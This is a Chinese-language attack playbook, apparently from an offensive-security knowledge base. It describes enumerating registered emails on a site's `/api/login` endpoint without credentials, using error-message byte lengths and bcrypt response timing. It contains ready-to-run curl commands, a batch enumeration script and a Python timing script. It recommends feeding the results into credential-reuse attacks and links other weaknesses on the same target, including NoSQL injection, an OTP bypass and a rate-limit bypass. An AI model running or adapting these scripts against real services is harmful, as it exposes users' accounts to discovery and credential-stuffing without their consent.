# /api/login —— 零凭据邮箱枚举（双信道：文案/长度 + bcrypt 时延）

## 适用前提
- Web 端登录为自研接口 `POST /api/login`，JSON 体 `{"email":"...","password":"..."}`。
- 失败文案按「账号不存在 / 存在有本地口令 / 存在但无本地口令（仅 OAuth·App 注册）」分叉；且口令校验走 bcrypt（仅邮箱存在时执行）。
- 零账号、零 Cookie、零 Authorization、零 recaptchaToken 即可打，无验证码、无频控。
- **必须直连**：`curl --noproxy '*'` / `requests.Session(trust_env=False)`；走代理会污染响应并破坏时延分层。

## 判据一：三态文案/字节长度（全部 HTTP 400）
| 分支 | body | HTTP | len |
|---|---|---|---|
| 邮箱不存在 | `{"message":"User not found"}` | 400 | 29 |
| 邮箱存在且有本地口令 | `{"message":"Password incorrect"}` | 400 | 33 |
| 邮箱存在但无本地口令（仅 OAuth/App 注册） | `{"message":"Set a new Password for your account"}` | 400 | 50 |
| 空邮箱（独立分支，不计入 oracle） | `{"message":"Email is required"}` | 400 | 32 |

判读只看 body 文案 + 字节数，**不要看状态码**——四态同为 400。

### 复现命令
```bash
T=https://<target>; P='WrongPass!123'   # 错口令必须固定，长度基线才稳定

# 阴性基线
curl -sS --noproxy '*' -o /tmp/b -w '%{http_code} %{size_download}\n' \
  -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"nobody_zzq_0001@example.com\",\"password\":\"$P\"}"; cat /tmp/b; echo
# → 400 29 {"message":"User not found"}

# 阳性基线（已知存在账号）
curl -sS --noproxy '*' -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"admin@<target>\",\"password\":\"$P\"}"
# → 400 33 {"message":"Password incorrect"}

# 第三态（仅 OAuth/App 注册）
curl -sS --noproxy '*' -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"<oauth-only-account>@gmail.com\",\"password\":\"$P\"}"
# → 400 50 {"message":"Set a new Password for your account"}

# 阴性对照：同站另一认证端点把三态合并
curl -sS --noproxy '*' -X POST "$T/api/mobile/auth" -H 'Content-Type: application/json' \
  -d "{\"method\":\"password\",\"email\":\"admin@<target>\",\"password\":\"$P\"}"
# → 401 40 {"error":"Incorrect email or password"}
```

批量脚本：
```bash
#!/usr/bin/env bash
# usage: bash enum_login.sh https://<target> emails.txt
set -u
T="${1:?usage: $0 https://<target> emails.txt}"; L="${2:?emails.txt}"
while read -r m; do
  [ -z "$m" ] && continue
  R=$(curl -sS --noproxy '*' -o /tmp/e.$$ -w '%{http_code} %{size_download}' \
      -X POST "$T/api/login" -H 'Content-Type: application/json' \
      -d "{\"email\":\"$m\",\"password\":\"WrongPass!123\"}")
  printf '%-42s %-8s %s\n' "$m" "$R" "$(cat /tmp/e.$$)"
  rm -f /tmp/e.$$
  sleep 0.8
done < "$L"
# 判读：400 29 = 不存在；400 33 = 存在且有口令；400 50 = 存在但无口令
```

## 判据二：bcrypt 分支时延（文案被统一后仍成立）
### 三步测量（缺一不可）
```bash
# 0) 空载基线（排除网络抖动）——本例中位 ≈ 0.105s
for i in $(seq 1 10); do curl -sS --noproxy '*' -o /dev/null -w '%{time_total}\n' https://<target>/api/env; done

# 1) 阴性组：随机不存在邮箱——本例中位 ≈ 0.167s，响应 400/29B
for i in $(seq 1 10); do
  curl -sS --noproxy '*' -o /dev/null -w '%{time_total} %{http_code} %{size_download}\n' \
    -X POST https://<target>/api/login -H 'Content-Type: application/json' \
    -d "{\"email\":\"nouser$i@example.com\",\"password\":\"WrongPass!123\"}"
done

# 2) 阳性组：已注册邮箱 + 同一错误口令——本例中位 ≈ 0.249s，响应 400/32B
#    注意剔除首轮 TLS 握手样本（首轮显著偏大）
for i in $(seq 1 15); do
  curl -sS --noproxy '*' -o /dev/null -w '%{time_total} %{http_code} %{size_download}\n' \
    -X POST https://<target>/api/login -H 'Content-Type: application/json' \
    -d '{"email":"<known-registered@example.com>","password":"WrongPass!123"}'
done
```

Python 参考：
```python
import statistics, time, requests
s = requests.Session(); s.trust_env = False
s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36'
URL = 'https://<target>/api/login'; BASE = 'https://<target>/api/env'
def tm(fn): 
    t0 = time.perf_counter(); fn(); return time.perf_counter() - t0
print('baseline', statistics.median([tm(lambda: s.get(BASE, timeout=15)) for _ in range(10)]))
print('registered', statistics.median([tm(lambda: s.post(URL, json={'email':'<known-registered@example.com>','password':'WrongPass!123'}, timeout=15)) for _ in range(15)]))
print('missing', statistics.median([tm(lambda: s.post(URL, json={'email':f'nouser{i}@example.com','password':'WrongPass!123'}, timeout=15)) for i in range(10)]))
```

判据：阳性中位 − 阴性中位 > 15ms 且两轮独立重复稳定 ⇒ 时延 oracle 成立。本例三段分层 105/167/249ms，A−B ≈ 82ms。若对不存在邮箱也执行 dummy bcrypt（等时防护）⇒ 两组同层，判否。

## 频率特性（实测）
判据一：0.8s/发串行，13 发共 16.2s，无 429、无验证码、无 IP 封禁。同站对照：`/api/mobile/auth` 的 **register** 分支连建 8 个号即触发 429「Too many accounts created from this network」→ 风控只挂在注册侧，登录侧没有。时延批量亦可并发提量（先串行标定再并发）。

## 影响与下游用法
1. 零凭据判定「某邮箱是否本站注册用户」，并区分其是否设有本地口令；
2. 是凭据复用验证的精确筛选器：只对 33B 分支凭据复用验证，50B 分支（仅 OAuth/App 注册）无口令可撞、直接跳过；
3. 时延信道是文案信道失效时的后备判据（运维统一错误串后仍可用）；
4. 可与同站其它枚举通道交叉验证（如 `/api/register` 的 Mongo 操作符注入布尔 oracle，见 kb#868）；
5. 可喂给同站信息泄露面（如 settings/屏蔽列表类接口回显的 blocked emails、blocked IPs）做账号归属推断。

## 证伪条件（任一出现即判定错误）
① 同一邮箱重复请求返回不同错误串；② 不存在的邮箱也返回 `Password incorrect`；③ 站点把错误串做了统一化处理（此时改用判据二）；④ 时延两组同层（等时 bcrypt）。
必须先用「阳性 + 阴性」双基线各复测 2 次，确认字节与中位数一致再批量。

## 常见失败原因
- 走代理 / 撞 WAF：响应变成 HTML 挑战页或 403 → 先确认 body 是不是 JSON；时延也会被代理抖动淹没。
- 邮箱大小写、Gmail 点号/加号等别名被服务端归一化 → 以字面精确值为准。
- 错口令不固定 → 长度基线漂移、bcrypt 路径耗时变化。
- 只看 HTTP 状态码（全 400）就下结论。
- 把 32B `Email is required`（空邮箱分支）误当第三态。
- 时延测量计入首轮 TLS 握手，或用多线程并发导致排队噪声。

## 关联
同一目标上的其它独立面（均不同接口/机制，不要混为一条）：
- kb#868 `/api/register` email 字段 Mongo 操作符注入（`$in`/`$regex` 布尔 oracle）
- kb#835 伪造 recaptchaToken 注册 + emailVerified=false 可登录
- kb#996 NextAuth OTP 第二因子服务端从未强制
- kb#959 请求体 email 字面量被当身份/归属键
- kb#933 `/api/mobile/auth` register 零验证码建号 + 60 天 JWT
- kb#1026 源站 :3000 直连 + XFF 采信（IP 级频控/封禁绕过原语）